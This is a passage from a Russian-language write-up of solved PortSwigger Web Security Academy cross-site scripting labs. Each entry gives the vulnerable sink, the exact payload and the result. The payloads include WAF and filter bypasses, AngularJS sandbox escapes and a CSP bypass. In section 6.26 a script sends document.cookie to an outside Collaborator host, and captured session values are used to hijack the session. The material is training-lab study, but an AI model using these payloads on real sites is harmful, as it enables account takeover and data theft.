- **Источники:** `report2` (`[p33]`, `[p98]`-`[p101]`), `report1` (`[p324]`-`[p327]`), скриншот `report2/image5.png`, чат `252c7dc1_parts/part_2.md` (`[279]`-`[280]`).

### 6.6 DOM XSS в атрибуте href через jQuery
- **Официальное название и сложность:** `DOM XSS in jQuery anchor href attribute sink using location.search source` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** На странице отправки отзыва `/feedback` скрипт через jQuery `$()` считывает URL-параметр `returnPath` из `location.search` и подставляет его в атрибут `href` ссылки `Back`. Цель - заставить ссылку `Back` вывести `alert(document.cookie)`.
- **Решение и точный Payload:**
  1. Точка входа: GET-параметр `returnPath` на `/feedback?returnPath=...`.
  2. Payload:
     ```text
     ?returnPath=javascript:alert(document.cookie)
     ```
  3. Наблюдаемый результат (`report2/image6.png`, `report1/image63.png`): при клике по кнопке `Back` отображены cookie, баннер `LAB Solved`.
- **Источники:** `report2` (`[p34]`, `[p103]`-`[p105]`), `report1` (`[p329]`-`[p331]`), скриншот `report2/image6.png`, чат `252c7dc1_parts/part_2.md` (`[281]`-`[282]`).

### 6.7 DOM XSS в селекторе jQuery через hashchange
- **Официальное название и сложность:** `DOM XSS in jQuery selector sink using a hashchange event` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Главная страница в обработчике события `hashchange` передает `location.hash` в устаревший селектор jQuery `$()`, который создает DOM-элементы при передаче HTML-разметки. Цель - доставить жертве эксплойт, вызывающий `print()`.
- **Решение и точный Payload:**
  1. Точка входа: Exploit Server (поле `Body`), автоматический триггер `hashchange` внутри `<iframe>` при загрузке.
  2. Payload (`part_2.md` `[290]`-`[293]` и `ag_b2e2ed0b` `[57]`):
     ```html
     <iframe src="https://YOUR-LAB-ID.web-security-academy.net/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>
     ```
  3. Выполнено `Store` и `Deliver exploit to victim`.
  4. Наблюдаемый результат (`report2/image7.png`, `report1/image64.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p35]`, `[p107]`-`[p109]`), `report1` (`[p333]`-`[p335]`), скриншот `report2/image7.png`, чаты `252c7dc1_parts/part_2.md` (`[290]`-`[293]`) и [ag_b2e2ed0b_dom_xss_jquery.md](./exported_chats/ag_b2e2ed0b_dom_xss_jquery.md).

### 6.8 DOM XSS в выражении AngularJS
- **Официальное название и сложность:** `DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-angularjs-expression
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Символы `<`, `>` и `"` HTML-кодируются, но поисковый вывод находится внутри директивы `ng-app` фреймворка AngularJS, который вычисляет выражения внутри `{{...}}`. Цель - выполнить `alert()` через выражение AngularJS.
- **Решение и точный Payload:**
  1. Точка входа: строка поиска (`search`).
  2. Payload:
     ```text
     {{$on.constructor('alert(1)')()}}
     ```
  3. Наблюдаемый результат (`report2/image8.png`, `report1/image65.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p36]`, `[p111]`-`[p113]`), `report1` (`[p337]`-`[p339]`), скриншот `report2/image8.png`, чаты `252c7dc1_parts/part_2.md` (`[294]`-`[295]`) и [codex_2026-11-11_01a1cbb6_xss_style_and_6_24.md](./exported_chats/codex_2026-11-11_01a1cbb6_xss_style_and_6_24.md) (`[168]`).

### 6.9 Отражённый DOM XSS
- **Официальное название и сложность:** `Reflected DOM XSS` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-reflected
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Эндпоинт `/search-results` возвращает JSON, который скрипт `searchResults.js` передает в `eval()`. Сервер экранирует двойную кавычку `"` обратным слешем (`\"`), но не экранирует сам символ `\`. Цель - выйти из JSON-строки и вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: строка поиска (`search`).
  2. Payload (в отчете `\` потерялся при вставке; точная строка из `part_2.md` `[296]`-`[297]`):
     ```text
     \"-alert(1)}//
     ```
  3. Сервер формирует `{"searchTerm":"\\"-alert(1)}//", "results":[]}`, где двойной обратный слеш экранирует сам себя, а кавычка закрывает строковое поле перед `-alert(1)}//`.
  4. Наблюдаемый результат (`report2/image9.png`, `report1/image66.png`): браузер вывел окно `alert` на домене `0a98001804d475bb816ede6b00f800d2.web-security-academy.net`, баннер `LAB Solved`.
- **Источники:** `report2` (`[p37]`, `[p115]`-`[p117]`), `report1` (`[p341]`-`[p343]`), скриншот `report2/image9.png`, чат `252c7dc1_parts/part_2.md` (`[296]`-`[297]`).

### 6.10 Хранимый DOM XSS
- **Официальное название и сложность:** `Stored DOM XSS` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-stored
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Клиентский скрипт отрисовки комментариев кодирует `<` и `>` через метод `String.prototype.replace('<', '&lt;')` со строковым аргументом, который заменяет только первое вхождение в тексте. Цель - обойти замену и вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: поле `comment` формы комментариев в блоге.
  2. Payload (в отчете теги исчезли при вставке; точная строка из `part_2.md` `[298]`-`[299]`):
     ```html
     <><img src=1 onerror=alert(1)>
     ```
  3. Наблюдаемый результат (`report2/image10.png`, `report1/image67.png`): при просмотре поста выведено окно `1` на `0ab5000c0491bcbf8330eb70002000e6.web-security-academy.net`, баннер `LAB Solved`.
- **Источники:** `report2` (`[p38]`, `[p119]`-`[p121]`), `report1` (`[p345]`-`[p347]`), скриншот `report2/image10.png`, чат `252c7dc1_parts/part_2.md` (`[298]`-`[299]`).

### 6.11 Отражённый XSS с блокировкой тегов и атрибутов
- **Официальное название и сложность:** `Reflected XSS into HTML context with most tags and attributes blocked` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-most-tags-and-attributes-blocked
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** WAF в параметре `search` отклоняет стандартные теги и события кодом `400`, пропуская `<body>` и событие `onresize`. Цель - автоматически вызвать `print()` в браузере жертвы без ее действий.
- **Решение и точный Payload:**
  1. В Burp Intruder перебором выявлены разрешенные элементы: тег `<body>` и атрибут `onresize`.
  2. На Exploit Server в поле `Body` размещен `<iframe>`, который при `onload` меняет ширину и вызывает `onresize` (`part_2.md` `[300]`-`[301]`):
     ```html
     <iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'>
     ```
  3. Выполнено `Store` и `Deliver exploit to victim`.
  4. Наблюдаемый результат (`report2/image11.png`, `report1/image68.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p39]`, `[p123]`-`[p125]`), `report1` (`[p349]`-`[p351]`), скриншот `report2/image11.png`, чат `252c7dc1_parts/part_2.md` (`[300]`-`[301]`).

### 6.12 Отражённый XSS с блокировкой всех тегов, кроме собственных
- **Официальное название и сложность:** `Reflected XSS into HTML context with all tags blocked except custom ones` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-all-standard-tags-blocked
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Фильтр блокирует все стандартные HTML-теги, но пропускает пользовательские имена тегов вроде `<xss>`. Цель - автоматически вывести `alert(document.cookie)` у жертвы.
- **Решение и точный Payload:**
  1. На Exploit Server в поле `Body` размещен редирект на URL с кастомным тегом `<xss id=x onfocus=alert(document.cookie) tabindex=1>` и фрагментом `#x` для автофокуса при загрузке (`part_2.md` `[302]`-`[305]`):
     ```html
     <script>
     location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dalert%28document.cookie%29%20tabindex=1%3E#x';
     </script>
     ```
  2. Выполнено `Store` и `Deliver exploit to victim`.
  3. Наблюдаемый результат (`report2/image12.png`, `report1/image69.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p40]`, `[p127]`-`[p129]`), `report1` (`[p353]`-`[p355]`), скриншот `report2/image12.png`, чат `252c7dc1_parts/part_2.md` (`[302]`-`[305]`).

### 6.13 Отражённый XSS с блокировкой обработчиков событий и href
- **Официальное название и сложность:** `Reflected XSS with event handlers and href attributes blocked` (`EXPERT`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-event-handlers-and-href-attributes-blocked
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Разрешены только отдельные теги (включая SVG), но все обработчики `on*` и атрибут `href` заблокированы. SVG-элемент `<animate>` позволяет динамически задать `href` для `<a>` уже на клиенте. Цель - внедрить вектор со словом `Click`, чтобы симулированный пользователь нажал на него и сработал `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: параметр `search`.
  2. Payload (`part_2.md` `[306]`-`[307]`):
     ```html
     <svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a>
     ```
     URL-вариант: `/?search=%3Csvg%3E%3Ca%3E%3Canimate+attributeName%3Dhref+values%3Djavascript%3Aalert(1)+%2F%3E%3Ctext+x%3D20+y%3D20%3EClick%20me%3C%2Ftext%3E%3C%2Fa%3E`
  3. Наблюдаемый результат (`report2/image13.png`, `report1/image70.png`): после клика по `Click me` выполнен `alert(1)`, баннер `LAB Solved`.
- **Источники:** `report2` (`[p41]`, `[p133]`-`[p135]`), `report1` (`[p359]`-`[p361]`), скриншот `report2/image13.png`, чат `252c7dc1_parts/part_2.md` (`[306]`-`[307]`).

### 6.14 Отражённый XSS с разрешённой SVG-разметкой
- **Официальное название и сложность:** `Reflected XSS with some SVG markup allowed` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-some-svg-markup-allowed
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** WAF блокирует обычные теги и события, но пропускает SVG-теги `<svg>`, `<animatetransform>` и событие `onbegin`. Цель - вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: строка поиска (`search`).
  2. Payload (`part_2.md` `[308]`-`[309]`, в тексте отчета осталась только часть `">`):
     ```html
     "><svg><animatetransform onbegin=alert(1)>
     ```
  3. Наблюдаемый результат (`report2/image14.png`, `report1/image71.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p42]`, `[p137]`-`[p138]`), `report1` (`[p363]`-`[p364]`), скриншот `report2/image14.png`, чат `252c7dc1_parts/part_2.md` (`[308]`-`[309]`).

### 6.15 Отражённый XSS в атрибуте с кодированием угловых скобок
- **Официальное название и сложность:** `Reflected XSS into attribute with angle brackets HTML-encoded` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-attribute-angle-brackets-html-encoded
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Поисковый запрос отражается внутри атрибута `value="..."` поля `<input>`, при этом `<` и `>` HTML-кодируются, но `"` остается без кодирования. Цель - выйти из атрибута `value` и вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: строка поиска (`search`).
  2. Payload:
     ```text
     " onmouseover="alert(1)
     ```
  3. Наблюдаемый результат (`report2/image15.png`, `report1/image72.png`): при наведении курсора на поле ввода сработал `alert(1)`, баннер `LAB Solved`.
- **Источники:** `report2` (`[p43]`, `[p140]`-`[p142]`), `report1` (`[p366]`-`[p368]`), скриншот `report2/image15.png`, чат `252c7dc1_parts/part_2.md` (`[312]`-`[313]`).

### 6.16 Хранимый XSS в href с кодированием двойных кавычек
- **Официальное название и сложность:** `Stored XSS into anchor href attribute with double quotes HTML-encoded` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-href-attribute-double-quotes-html-encoded
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Поле `website` комментария подставляется в атрибут `href="..."` ссылки на имени автора, двойные кавычки кодируются. Схема `javascript:` выполняется при клике без выхода из кавычек. Цель - вызвать `alert()` при клике на имя автора.
- **Решение и точный Payload:**
  1. Точка входа: поле `website` формы `POST /post/comment`.
  2. Payload:
     ```text
     javascript:alert(1)
     ```
  3. Наблюдаемый результат (`report2/image16.png`, `report1/image73.png`): при клике по имени автора сработал `alert(1)`, баннер `LAB Solved`.
- **Источники:** `report2` (`[p44]`, `[p144]`-`[p146]`), `report1` (`[p370]`-`[p372]`), скриншот `report2/image16.png`, чат `252c7dc1_parts/part_2.md` (`[314]`-`[315]`).

### 6.17 Отражённый XSS в теге canonical
- **Официальное название и сложность:** `Reflected XSS in canonical link tag` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-canonical-link-tag
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Текущий URL отражается в одинарных кавычках в невидимом теге `<link rel="canonical" href='...'>` (`<>` экранированы). В Chrome атрибуты `accesskey` и `onclick` позволяют сфокусировать и активировать скрытый элемент горячей клавишей. Цель - вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: query-строка главной страницы (тестировалось в Chrome).
  2. Payload:
     ```text
     /?'accesskey='x'onclick='alert(1)
     ```
  3. Нажато сочетание клавиш `Alt+Shift+X`.
  4. Наблюдаемый результат (`report2/image17.png`, `report1/image74.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p45]`, `[p148]`-`[p150]`), `report1` (`[p374]`-`[p376]`), скриншот `report2/image17.png`, чат `252c7dc1_parts/part_2.md` (`[316]`-`[317]`).

### 6.18 Отражённый XSS в строке JavaScript с экранированием
- **Официальное название и сложность:** `Reflected XSS into a JavaScript string with single quote and backslash escaped` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-single-quote-backslash-escaped
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Ввод попадает в JS-переменную `var searchTerms = '...'`, где `'` и `\` экранируются, но угловые скобки `<` и `>` пропускаются. HTML-парсер закрывает блок `<script>` на первом `</script>` даже внутри JS-строки. Цель - вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: строка поиска (`search`).
  2. Payload (в тексте отчета теги пропали при вставке; точная строка из `part_2.md` `[318]`-`[319]`):
     ```html
     </script><script>alert(1)</script>
     ```
  3. Наблюдаемый результат (`report2/image18.png` с алертом `1` на `0a17008f0474f59e802935b300d000ba.web-security-academy.net` и `report2/image19.png` с `LAB Solved`; в `report1` - `image75.png`, `image76.png`).
- **Источники:** `report2` (`[p46]`, `[p152]`-`[p155]`), `report1` (`[p378]`-`[p381]`), скриншоты `report2/image18.png`, `report2/image19.png`, чат `252c7dc1_parts/part_2.md` (`[318]`-`[319]`).

### 6.19 Отражённый XSS в строке JavaScript с кодированием
- **Официальное название и сложность:** `Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-double-quotes-encoded-single-quotes-escaped
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Внутри JS-строки `<>` и `"` HTML-кодированы, а `'` экранируется как `\'`, но символ `\` не экранирован. Передача `\'` приводит к появлению `\\'`, где два слеша нейтрализуют друг друга и оставляют кавычку закрывающей. Цель - вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: строка поиска (`search`).
  2. Payload (в отчете `\` потерялся; точная строка из `part_2.md` `[320]`-`[321]`):
     ```text
     \'-alert(1)//
     ```
  3. Наблюдаемый результат (`report2/image20.png`, `report1/image77.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p47]`, `[p157]`-`[p158]`), `report1` (`[p383]`-`[p384]`), скриншот `report2/image20.png`, чат `252c7dc1_parts/part_2.md` (`[320]`-`[321]`).

### 6.20 Отражённый XSS в URL JavaScript с блокировкой символов
- **Официальное название и сложность:** `Reflected XSS in a JavaScript URL with some characters blocked` (`EXPERT`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-url-some-characters-blocked
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Параметр `postId` подставляется в `javascript:fetch(...)` ссылки `Back to blog`, при этом пробелы и круглые скобки `()` блокируются. Без скобок код выполняется через переопределение `toString` стрелочной функцией `x=>{throw/**/onerror=alert,1337}` и преобразование `window+''`. Цель - вызвать `alert` с числом `1337`.
- **Решение и точный Payload:**
  1. По чату `part_2.md` (`[322]`-`[330]`): первые попытки в поиске и с незакрытой фигурной скобкой объекта `fetch` не срабатывали или давали `about:blank#blocked` (при открытии ссылки в новой вкладке).
  2. Точка входа: страница статьи `/post?postId=...`, с обязательным закрытием объекта `fetch` (`&'},`) и хвоста (`{x:'`).
  3. Рабочий URL-пейлоад (`part_2.md` `[327]`):
     ```text
     https://YOUR-LAB-ID.web-security-academy.net/post?postId=5&'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'
     ```
  4. Обычный клик левой кнопкой мыши по `Back to blog`.
  5. Наблюдаемый результат (`report2/image21.png`, `report1/image78.png`): алерт с `1337`, баннер `LAB Solved`.
- **Источники:** `report2` (`[p48]`, `[p160]`-`[p162]`), `report1` (`[p386]`-`[p388]`), скриншот `report2/image21.png`, чат `252c7dc1_parts/part_2.md` (`[322]`-`[330]`).

### 6.21 Отражённый XSS в JavaScript с кодированием угловых скобок
- **Официальное название и сложность:** `Reflected XSS into a JavaScript string with angle brackets HTML encoded` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Поисковый запрос попадает внутрь JS-переменной `var searchTerms = '...'`. Угловые скобки HTML-кодируются, но одинарная кавычка не экранируется. Цель - выйти из строки и вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: строка поиска (`search`).
  2. Payload (`part_2.md` `[332]`):
     ```text
     ';alert(1)//
     ```
  3. Наблюдаемый результат (`report2/image22.png`, `report1/image79.png`): баннер `LAB Solved`. (Примечание: в тексте отчета отмечено, что эта задача была пропущена ранее и решена на этапе `6.21`).
- **Источники:** `report2` (`[p49]`, `[p164]`-`[p166]`), `report1` (`[p390]`-`[p392]`), скриншот `report2/image22.png`, чаты `252c7dc1_parts/part_2.md` (`[331]`-`[332]`) и [ag_76a7cc57_xss_js_string_and_angular.md](./exported_chats/ag_76a7cc57_xss_js_string_and_angular.md).

### 6.22 Хранимый XSS в onclick с экранированием одинарных кавычек
- **Официальное название и сложность:** `Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-onclick-event-angle-brackets-double-quotes-html-encoded-single-quotes-backslash-escaped
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Значение `website` подставляется внутрь строкового аргумента внутри обработчика `onclick="..."`, где `<`, `>`, `"` кодируются, а `'` и `\` экранируются. HTML-сущность `&apos;` проходит серверный фильтр и декодируется браузером в одинарную кавычку до разбора JS. Цель - вызвать `alert()` при клике на имя автора комментария.
- **Решение и точный Payload:**
  1. Точка входа: поле `website` формы `POST /post/comment`.
  2. Payload (в отчете `&apos;` при экспорте из Word отобразилось как `'`; точная строка из `part_2.md` `[334]` и `codex_01a1cbb6` `[267]`):
     ```text
     http://foo?&apos;-alert(1)-&apos;
     ```
  3. Наблюдаемый результат (`report2/image23.png`, `report1/image80.png`): после клика по имени автора комментария выполнен `alert(1)`, баннер `LAB Solved`.
- **Источники:** `report2` (`[p50]`, `[p168]`-`[p170]`), `report1` (`[p394]`-`[p396]`), скриншот `report2/image23.png`, чаты `252c7dc1_parts/part_2.md` (`[333]`-`[334]`) и [codex_2026-11-11_01a1cbb6_xss_style_and_6_24.md](./exported_chats/codex_2026-11-11_01a1cbb6_xss_style_and_6_24.md).

### 6.23 Отражённый XSS в шаблонной строке JavaScript
- **Официальное название и сложность:** `Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-template-literal-angle-brackets-single-double-quotes-backslash-backticks-escaped
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Поисковый запрос отражается внутри шаблонного литерала ES6 (`` `...` ``), где все кавычки, обратные слеши и угловые скобки экранированы/закодированы, но работает интерполяция `${...}`. Цель - вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: строка поиска (`search`).
  2. Payload:
     ```text
     ${alert(1)}
     ```
  3. Наблюдаемый результат (`report2/image24.png`, `report1/image81.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p51]`, `[p172]`-`[p174]`), `report1` (`[p398]`-`[p400]`), скриншот `report2/image24.png`, чаты `252c7dc1_parts/part_2.md` (`[335]`-`[336]`) и [codex_2026-11-11_01a1cbb6_xss_style_and_6_24.md](./exported_chats/codex_2026-11-11_01a1cbb6_xss_style_and_6_24.md).

### 6.24 Выход из песочницы AngularJS без строк
- **Официальное название и сложность:** `Reflected XSS with AngularJS sandbox escape without strings` (`EXPERT`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Страница использует AngularJS с отключенной `$eval` и запретом строковых литералов, а форма поиска ограничивает длину до 120 символов (`Search term cannot exceed 120 characters`). Через подмену `String.prototype.charAt` на `[].join` ломается проверка песочницы, а строка `x=alert(1)` собирается через `fromCharCode` для фильтра `orderBy` из отдельного query-параметра. Цель - вызвать `alert(1)`.
- **Решение и точный Payload:**
  1. По чатам `part_2.md` (`[340]`-`[350]`), `codex_01a1d636` и `ag_76a7cc57`: ввод полной строки в поле поиска отклонялся ошибкой `Search term cannot exceed 120 characters`; сокращенный 114-символьный вариант `a=toString().constructor;...` внутри `search` также не сработал.
  2. Рабочий обход через адресную строку (`codex_2026-11-13_01a1d636_xss_6_24_6_25.md` `[54]`), где `search=1`, а выражение передано отдельным GET-параметром после `&`:
     ```text
     /?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
     ```
  3. Наблюдаемый результат (`report2/image25.png`, `report1/image82.png`): выведено `3 search results for {{value}}`, сработал `alert(1)`, баннер `LAB Solved`.
- **Источники:** `report2` (`[p52]`, `[p176]`-`[p178]`), `report1` (`[p402]`-`[p404]`), скриншот `report2/image25.png`, чаты `252c7dc1_parts/part_2.md` (`[339]`-`[351]`), [ag_76a7cc57_xss_js_string_and_angular.md](./exported_chats/ag_76a7cc57_xss_js_string_and_angular.md), [codex_2026-11-11_01a1cbb6_xss_style_and_6_24.md](./exported_chats/codex_2026-11-11_01a1cbb6_xss_style_and_6_24.md), [codex_2026-11-13_01a1d636_xss_6_24_6_25.md](./exported_chats/codex_2026-11-13_01a1d636_xss_6_24_6_25.md).

### 6.25 Выход из песочницы AngularJS и обход CSP (Отражённый XSS, AngularJS и CSP)
- **Официальное название и сложность:** `Reflected XSS with AngularJS sandbox escape and CSP` (`EXPERT`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp
- **Статус:** В `report1`/`report2` отмечена как `Не засчитывается` со скриншотом `Not solved` (`report2/image26.png`), фактически засчитана на дашборде к концу Блока 6 (`report2/image31.png`: `6 of 39 Expert`) и повторно пройдена/оформлена в платной зоне `report3` / `report3_paid` (`Solved`, `report3_paid/image27.png`).
- **Суть уязвимости и цель:** Строгая CSP блокирует встроенные скрипты, бэкенд ограничивает длину параметра `search` до 80 символов (`Search term cannot exceed 80 characters`), а AngularJS блокирует прямой доступ к `window` и `eval`. Цель - обойти CSP и песочницу через атрибут `ng-focus`, цепочку событий (`$event.path` или `$event.composedPath()`), фильтр `orderBy` и доставить жертве вызов `alert(document.cookie)` через Exploit Server.
- **Решение и точный Payload:**
  1. На этапе `report2` (2026-11-13, `ag_76a7cc57` `[172]`-`[312]`): первый вариант с `autofocus` превышал лимит 80 символов, а `$event.path` не срабатывал локально в современном Chromium 156 (удален в пользу `$event.composedPath()`). На `report2/image26.png` зафиксировано срабатывание модального окна на стенде `0afb00d70343e9778025ad43001e004f.web-security-academy.net` при статусе `LAB Not solved`.
  2. На этапе `report3` (2026-12-03 - 2026-12-04, `part_3.md` `[728]`-`[765]`): при открытии стенда `0a4e005b03dd77b180d303a600bb0094.web-security-academy.net` уже отображался статус `Solved`; в ходе повторного разбора использован укороченный тег `<input>` с `id=x`/`autofocus`, `ng-focus` и фильтром `orderBy` через редирект на Exploit Server (70-символьный вариант с `$event.path` из `ag_76a7cc57` для бота либо 78-символьный `<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>` с `#x` в URL):
     ```html
     <script>
     location='https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.path|orderBy:%27(z=alert)(document.cookie)%27%3E#x';
     </script>
     ```
     (и вариант с `$event.composedPath()` в `part_3.md` `[741]`, `[765]`).
  3. Наблюдаемый результат (`report3_paid/image27.png`): при доставке через Exploit Server выведены cookie и получен статус `LAB Solved`.
- **Источники:** `report2` (`[p53]`, `[p180]`-`[p182]`), `report1` (`[p406]`-`[p408]`), `report3` (`[p164]`-`[p167]`), `report3_paid` (`[p58]`, `[p173]`-`[p176]`), скриншоты `report2/image26.png`, `report2/image31.png`, `report3_paid/image27.png`, чаты [ag_76a7cc57_xss_js_string_and_angular.md](./exported_chats/ag_76a7cc57_xss_js_string_and_angular.md), `252c7dc1_parts/part_2.md` (`[343]`-`[355]`), `part_3.md` (`[728]`-`[765]`), [codex_2026-11-13_01a1d636_xss_6_24_6_25.md](./exported_chats/codex_2026-11-13_01a1d636_xss_6_24_6_25.md), [codex_2026-11-13_01a1d63c_xss_6_25.md](./exported_chats/codex_2026-11-13_01a1d63c_xss_6_25.md) (обращение прервалось без вывода решения).

### 6.26 Использование XSS для кражи cookie (XSS и компрометация cookie)
- **Официальное название и сложность:** `Exploiting cross-site scripting to steal cookies` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-stealing-cookies
- **Статус:** В `report1` (`[p410]`-`[p413]`) и `report2` (`[p54]`, `[p184]`-`[p187]`) пропущена с пометкой `Платно`. Полностью решена 2026-12-05 после оформления Burp Suite Professional, включена в платную зону `report3` / `report3_paid` (`Solved`).
- **Суть уязвимости и цель:** Хранимая XSS в комментариях блога (`POST /post/comment`), симулированная жертва просматривает все комментарии, а cookie `session` не защищена флагом `HttpOnly`. Фаервол платформы блокирует внешние домены кроме Burp Collaborator. Цель - перехватить `session` жертвы и выдать себя за нее.
- **Решение и точный Payload:**
  1. На этапе `report2` автор отложил задачу из-за отсутствия Collaborator (`ag_76a7cc57` `[757]`, `ag_ef1df172`).
  2. На этапе `report3` (2026-12-05, `part_4.md` `[770]`-`[809]`): на стенде `0a2b00dd03c3d93e81e9396e002d0043.web-security-academy.net` с Collaborator-доменом `z225ubk9wio5d8lvmtibbja6rxxolf94.oastify.com`:
     - Первая попытка через `fetch(..., {headers:{'Cookie':...}})` пришла в Collaborator от `Mozilla/5.0 (Victim)` без cookie, так как `Cookie` является запрещенным заголовком в Fetch API.
     - Исправленный payload передает `document.cookie` в параметре URL (`part_4.md` `[785]`, `[806]`):
       ```html
       <script>
       fetch('https://z225ubk9wio5d8lvmtibbja6rxxolf94.oastify.com/?c=' + encodeURIComponent(document.cookie));
       </script>
       ```
       (в ходе обсуждения также приводился вариант с `btoa(document.cookie)`).
  3. В Burp Collaborator получена строка жертвы (`part_4.md` `[806]` строка 290): `secret=vAGQPljpCyRY0wglf23v20yjIWooLyC5; session=2q1pJLe3UChbRRCwS5fBtaOL9u7zGXiA`.
  4. Через Burp Proxy Intercept в запросе `GET /` собственная cookie `session` заменена на `2q1pJLe3UChbRRCwS5fBtaOL9u7zGXiA`.
  5. Наблюдаемый результат (`report3_paid/image28.png`): баннер `Congratulations, you solved the lab!`.
- **Источники:** `report1` (`[p410]`-`[p413]`), `report2` (`[p54]`, `[p184]`-`[p187]`), `report3` (`[p169]`-`[p172]`), `report3_paid` (`[p59]`, `[p178]`-`[p181]`), скриншот `report3_paid/image28.png`, чаты `252c7dc1_parts/part_4.md` (`[770]`-`[809]`), [ag_76a7cc57_xss_js_string_and_angular.md](./exported_chats/ag_76a7cc57_xss_js_string_and_angular.md), [ag_ef1df172_xss_cookie_theft.md](./exported_chats/ag_ef1df172_xss_cookie_theft.md).

### 6.27 Использование XSS для перехвата паролей
- **Официальное название и сложность:** `Exploiting cross-site scripting to capture passwords` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-capturing-passwords
